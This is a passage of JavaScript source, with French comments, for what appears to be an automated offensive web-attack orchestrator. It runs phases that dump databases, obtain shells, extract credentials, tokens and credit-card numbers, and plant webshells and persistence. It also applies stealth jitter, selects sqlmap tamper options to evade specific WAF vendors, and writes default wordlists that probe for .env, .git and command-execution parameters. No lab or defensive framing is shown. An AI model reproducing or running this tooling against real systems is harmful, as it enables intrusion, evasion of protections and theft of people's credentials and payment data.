    if (v8.exploitation_engine?.enabled !== false && this.OmniPlus?.get('exploitEngine')) {
      try {
        this.log('[V8.5] Running Exploitation Engine...');
        const r = await this.OmniPlus.runExploitationEngine(target, ctx);
        if (r.findings) {
          for (const f of r.findings) {
            if (this.BrainV6) this.BrainV6.state.findings.push(f);
            this.onFinding(f);
          }
        }
        if (r.dbsDumped > 0 || r.shellsObtained > 0) {
          this.log('[V8.5] ' + r.dbsDumped + ' DBs dumped, ' + r.shellsObtained + ' shells');
        }
        ctx.exploitationResults = r;
        ctx.extractedData = r.extractedData;
      } catch (e) { this.log('[V8.5] Exploitation error: ' + e.message, 'warn'); }
    }

    // 3. Data Extractor
    if (v8.data_extractor?.enabled !== false && this.OmniPlus?.get('dataExtractor')) {
      try {
        this.log('[V8.5] Running Data Extractor...');
        const r = await this.OmniPlus.runDataExtractor(target, ctx);
        if (r.extractedData?.credentials?.length > 0) {
          this.log('[V8.5] Credentials: ' + r.extractedData.credentials.length);
          this.log('[V8.5] Tokens: ' + r.extractedData.tokens.length);
          this.log('[V8.5] Credit Cards: ' + r.extractedData.creditCards.length);
        }
      } catch (e) { this.log('[V8.5] Data Extractor error: ' + e.message, 'warn'); }
    }

    // 4. Post-Exploit (shells, webshells, persistence)
    if (v8.post_exploit?.enabled !== false && this.OmniPlus?.get('postExploit')) {
      try {
        this.log('[V8.5] Running Post-Exploit...');
        await this.OmniPlus.runPostExploit(target, ctx);
      } catch (e) { this.log('[V8.5] Post-Exploit error: ' + e.message, 'warn'); }
    }

    this.log('[V8.5] Exploitation phase complete');
  }



  /**
   * Pool d'exécution concurrente avec throttling et circuit breaker
   */
  async executeConcurrent(tasks) {
    const results = [];
    const priorityOrder = { critical: 0, high: 1, medium: 2, low: 3 };
    tasks.sort((a, b) => (priorityOrder[a.priority] || 99) - (priorityOrder[b.priority] || 99));

    // Filtrer les outils en circuit breaker
    const executable = tasks.filter(t => !this.isCircuitBroken(t.tool));
    const skipped = tasks.filter(t => this.isCircuitBroken(t.tool));
    for (const s of skipped) {
      this.log(`[TASK] ${s.tool} skipped (circuit breaker)`, 'warn');
      results.push({ tool: s.tool, success: false, error: 'circuit_breaker', skipped: true });
      this.metrics.skippedTasks++;
    }

    if (executable.length === 0) return results;

    const slots = Math.min(this.config.maxConcurrentTasks, executable.length);
    this.log(`[ORCH] ${executable.length} tasks / ${slots} slots`);

    // Pool avec sémaphore
    let idx = 0;
    const runWorker = async (workerId) => {
      while (idx < executable.length) {
        const task = executable[idx++];
        const t0 = Date.now();

        // Appliquer le délai Stealth si activé
        if (this.config.stealthMode && this.Stealth) {
          await this.Stealth.applyJitter();
        }

        try {
          const result = await this.executeTask(task);
          results.push(result);
          this.metrics.totalTasks++;
          if (result.success) {
            this.metrics.successfulTasks++;
            if (result.duration) {
              const avg = this.metrics.averageTaskTime || 0;
              const n = this.metrics.totalTasks;
              this.metrics.averageTaskTime = (avg * (n - 1) + result.duration) / n;
            }
          } else {
            this.metrics.failedTasks++;
            if (!result.skipped) this.recordToolFailure(task.tool);
          }
        } catch (err) {
          results.push({ tool: task.tool, success: false, error: err.message });
          this.metrics.failedTasks++;
          this.recordToolFailure(task.tool);
        }
      }
    };

    const workers = Array.from({ length: slots }, (_, i) => runWorker(i));
    await Promise.all(workers);

    return [...results, ...skipped.map(s => ({ tool: s.tool, success: false, skipped: true }))];
  }

  /**
   * Exécution d'une tâche avec timeout et gestion d'erreur
   */
  async executeTask(task) {
    const startTime = Date.now();
    const toolPath = this.resolveToolPath(task.tool);

    if (!toolPath) {
      return { tool: task.tool, success: false, error: 'not_found', duration: 0, skipped: true };
    }

    if (!fs.existsSync(toolPath)) {
      this.log(`[TASK] ${task.tool} binary missing — skipping`, 'warn');
      return { tool: task.tool, success: false, error: 'binary_missing', duration: 0, skipped: true };
    }

    const displayArgs = (task.args || []).filter(a => !a.startsWith('-o') && !a.startsWith('--output')).slice(0, 6);
    this.log(`[TASK] ${task.tool} ${displayArgs.join(' ')}`);

    const timeoutMs = task.timeout || this.config.taskTimeout;

    return new Promise((resolve) => {
      let timedOut = false;
      const timer = setTimeout(() => {
        timedOut = true;
        try { proc.kill('SIGKILL'); } catch {}
        this.log(`[TASK] ${task.tool} timeout (${timeoutMs}ms)`, 'warn');
      }, timeoutMs);

      const proc = spawn(toolPath, task.args || [], {
        env: { ...process.env, PYTHONUNBUFFERED: '1' },
        stdio: ['ignore', 'pipe', 'pipe']
      });

      let stdout = '';
      let stderr = '';
      const MAX_OUTPUT = 5 * 1024 * 1024; // 5MB max

      proc.stdout.on('data', (d) => {
        if (stdout.length < MAX_OUTPUT) stdout += typeof d === 'string' ? d : d.toString('utf8');
      });
      proc.stderr.on('data', (d) => {
        if (stderr.length < MAX_OUTPUT) stderr += typeof d === 'string' ? d : d.toString('utf8');
      });

      proc.on('close', (code) => {
        clearTimeout(timer);
        if (timedOut) {
          resolve({ tool: task.tool, success: false, error: 'timeout', stdout, stderr, duration: Date.now() - startTime });
          return;
        }
        const success = code === 0 || (task.allowPartial && stdout.length > 0);
        if (stdout.length > 0) {
          const outFile = path.join(this.config.outputDir, 'tasks', `${task.tool}_${Date.now()}.out`);
          try { fs.writeFileSync(outFile, stdout.slice(0, MAX_OUTPUT)); } catch {}
        }
        resolve({ tool: task.tool, success, exitCode: code, stdout, stderr, args: task.args, duration: Date.now() - startTime });
      });

      proc.on('error', (err) => {
        clearTimeout(timer);
        resolve({ tool: task.tool, success: false, error: err.message, stdout, stderr, duration: Date.now() - startTime });
      });
    });
  }

  /**
   * Circuit breaker: après 3 échecs, désactive un outil pour cette session
   */
  recordToolFailure(tool) {
    const count = (this.state.toolFailures.get(tool) || 0) + 1;
    this.state.toolFailures.set(tool, count);
    if (count >= 3) {
      this.state.circuitBreakers.set(tool, Date.now());
      this.log(`[ORCH] Circuit breaker OPEN for ${tool} (${count} failures)`, 'warn');
    }
  }

  isCircuitBroken(tool) {
    return this.state.circuitBreakers.has(tool);
  }

  /**
   * Construction des flags tamper SQLMap basés sur le WAF
   */
  buildWAFTamperFlags() {
    if (!this.state.wafDetected || !this.state.wafType) return [];
    const waf = this.state.wafType.toLowerCase();
    const flags = [];
    if (waf.includes('cloudflare')) flags.push('between', 'randomcase', 'space2comment', 'charencode');
    else if (waf.includes('modsecurity')) flags.push('space2comment', 'randomcase', 'between', 'percentage');
    else if (waf.includes('akamai')) flags.push('between', 'modsecurityversioned', 'randomcase');
    else if (waf.includes('f5')) flags.push('space2comment', 'between', 'chardoubleencode');
    else if (waf.includes('imperva')) flags.push('space2comment', 'randomcase', 'charencode');
    else flags.push('space2comment', 'randomcase');
    return flags;
  }

  /**
   * Résolution de chemin d'outil avec fallback which
   */
  resolveToolPath(name) {
    const toolMap = {
      nmap: '/usr/bin/nmap', nuclei: '/usr/local/bin/nuclei', httpx: '/usr/local/bin/httpx',
      sqlmap: '/usr/bin/sqlmap', whatweb: '/usr/local/bin/whatweb', ffuf: '/usr/local/bin/ffuf',
      subfinder: '/usr/local/bin/subfinder', gau: '/usr/local/bin/gau', katana: '/usr/local/bin/katana',
      gobuster: '/usr/local/bin/gobuster', amass: '/usr/local/bin/amass',
      'xss-hunter': path.join(__dirname, 'xss-hunter.js'),
      'shadowdb': path.join(__dirname, '..', 'shadowdb.py'),
    };
    const resolved = toolMap[name];
    if (resolved) {
      if (fs.existsSync(resolved)) return resolved;
      try {
        const found = execSync(`which ${name} 2>/dev/null`, { encoding: 'utf8' }).trim();
        if (found && fs.existsSync(found)) return found;
      } catch {}
    }
    // Try which for any name not in map
    if (!toolMap[name]) {
      try {
        const found = execSync(`which ${name} 2>/dev/null`, { encoding: 'utf8' }).trim();
        if (found) return found;
      } catch {}
    }
    return resolved || null;
  }

  /**
   * Résolution de wordlist avec création de fallback si absente
   */
  resolveWordlist(name) {
    const paths = [
      path.join('/home/mass/pentest/wordlists', name),
      path.join(__dirname, '..', 'wordlists', name),
      path.join(__dirname, '..', name),
      `/usr/share/wordlists/${name}`,
      `/usr/share/seclists/Discovery/Web-Content/${name}`,
    ];
    for (const p of paths) {
      if (fs.existsSync(p)) return p;
    }
    // Créer un fallback minimal
    const fallbackDir = path.join(__dirname, '..', 'wordlists');
    if (!fs.existsSync(fallbackDir)) fs.mkdirSync(fallbackDir, { recursive: true });
    const fallbackPath = path.join(fallbackDir, name);
    if (!fs.existsSync(fallbackPath)) {
      const defaults = {
        'dirb-common.txt': ['admin', 'login', 'wp-admin', 'api', 'backup', 'test', 'dev', 'config', '.git', '.env', 'robots.txt', '.htaccess', 'console', 'debug', 'portal', 'dashboard', 'upload', 'download', 'files', 'tmp', 'old', 'new', 'beta', 'staging', 'vendor', 'node_modules', 'src', 'assets', 'static', 'public', 'private', 'include', 'includes', 'cgi-bin', 'shell', 'cmd', 'status', 'health', 'info', 'version', 'metrics', 'graphql', 'swagger', 'openapi.json', 'sitemap.xml', 'crossdomain.xml', 'phpinfo.php', 'info.php', 'test.php'].join('\n'),
        'params.txt': ['id', 'page', 'file', 'path', 'url', 'redirect', 'next', 'return', 'ref', 'user', 'username', 'pass', 'password', 'token', 'auth', 'key', 'api_key', 'search', 'query', 'q', 'lang', 'locale', 'action', 'do', 'cmd', 'exec', 'command', 'debug', 'test', 'type', 'format', 'callback', 'jsonp', 'data', 'value', 'name', 'email', 'message', 'comment', 'content', 'body', 'text', 'title', 'sort', 'order', 'dir', 'limit', 'offset', 'page', 'start', 'end'].join('\n'),
        'graphql.txt': ['graphql', 'gql', 'graphiql', 'playground', 'query', 'mutation', 'subscription', 'api/graphql', 'v1/graphql', 'v2/graphql', 'graph', 'graphql/query'].join('\n'),
      };
      const content = defaults[name] || 'admin\nlogin\napi\ntest\ndev\nbackup\nconfig\n';
      fs.writeFileSync(fallbackPath, content);
      this.log(`[ORCH] Created fallback wordlist: ${fallbackPath}`, 'info');
    }
    return fallbackPath;
  }

  taskOutputFile(prefix) {
    return path.join(this.config.outputDir, 'tasks', `${prefix}_${Date.now()}.txt`);
  }

  extractDomain(target) {
    try { return new URL(target).hostname; }
    catch { return target.replace(/^https?:\/\//, '').split('/')[0]; }
  }

  log(msg, level = 'info') {
    const ts = new Date().toISOString().slice(11, 19);
    this.onLog(`[${ts}] ${msg}`, level);
    this.state.taskHistory.push({ time: Date.now(), level, msg });
  }

  getMetrics() {
    return {
      ...this.metrics,
      successRate: this.metrics.totalTasks > 0
        ? ((this.metrics.successfulTasks / this.metrics.totalTasks) * 100).toFixed(1) + '%'
        : '0%',
      phaseTiming: this.metrics.phaseTiming,
      status: this.state.status,
      elapsed: Date.now() - this.state.startTime,
      findings: this.BrainV6?.state?.findings?.length || 0,
      chains: this.ChainBuilder?.generatedChains?.length || 0,
      wafDetected: this.state.wafDetected ? this.state.wafType : false,
    };
  }

  async shutdown() {
    this.state.status = 'stopped';
    for (const [, entry] of this.state.activeTasks) {
      try { if (entry.proc) entry.proc.kill('SIGKILL'); } catch {}
    }
    this.state.activeTasks.clear();
    this.log('[ORCH] Shutdown complete');
  }
}

module.exports = OrchestratorV6;
